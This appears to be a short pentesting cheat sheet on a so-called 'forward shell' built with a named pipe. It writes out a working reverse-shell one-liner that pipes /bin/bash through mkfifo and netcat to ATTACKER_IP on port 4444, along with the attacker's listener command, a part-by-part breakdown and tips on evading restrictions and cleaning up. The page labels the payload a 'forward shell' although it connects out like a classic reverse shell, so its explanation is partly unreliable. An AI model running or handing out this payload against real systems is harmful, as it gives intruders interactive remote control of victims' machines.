# Forward Shell

A **Forward Shell** is used when neither a reverse shell nor a bind shell can be established due to firewall restrictions.

Instead of opening a traditional socket, it uses a **FIFO (named pipe)** to simulate interactive communication.

- Not a "direct" shell like reverse or bind
- Relies on redirections and special files
- Useful when only certain traffic types are allowed

---

## What is `mkfifo`?

`mkfifo` creates a special file called a **FIFO (First In First Out)** — a named pipe that acts as a communication channel between processes.

```bash
mkfifo /tmp/f
```

This creates a special file at `/tmp/f` that works as a named pipe.

---

## How It Works

```
Attacker <-----> TCP Socket <-----> FIFO <-----> /bin/bash
```

1. Create a FIFO on the victim
2. Make the shell read from the FIFO
3. Redirect output through a network connection
4. Achieve bidirectional communication

---

## Classic Payload (Victim)

```bash
mkfifo /tmp/f
cat /tmp/f | /bin/bash -i 2>&1 | nc ATTACKER_IP 4444 > /tmp/f
```

| Part | Role |
|---|---|
| `mkfifo /tmp/f` | Creates the communication channel |
| `cat /tmp/f` | Reads incoming commands |
| `/bin/bash -i` | Executes interactive shell |
| `2>&1` | Redirects stderr |
| `nc ATTACKER_IP 4444` | Sends output to attacker |
| `> /tmp/f` | Returns input back to shell (closes the loop) |

This is a closed circuit.

---

## Listener (Attacker)

```bash
nc -nlvp 4444
```

---

## Why It Works When Others Fail

- Does not depend on `-e` flag
- Does not require special netcat features
- Can evade simple restrictions
- Uses standard system redirections

---

## Comparison

| Type | Who Opens Socket | Who Listens |
|---|---|---|
| Reverse | Victim does `connect()` | Attacker |
| Bind | Victim does `listen()` | Victim |
| Forward | Shell ↔ FIFO ↔ socket chain | Depends on flow |

---

## Key Reminders

- Always use `/tmp` (usually writable)
- Clean up the FIFO after use: `rm /tmp/f`
- If it hangs → likely missing `2>&1`
- Verify IP and port if connection fails
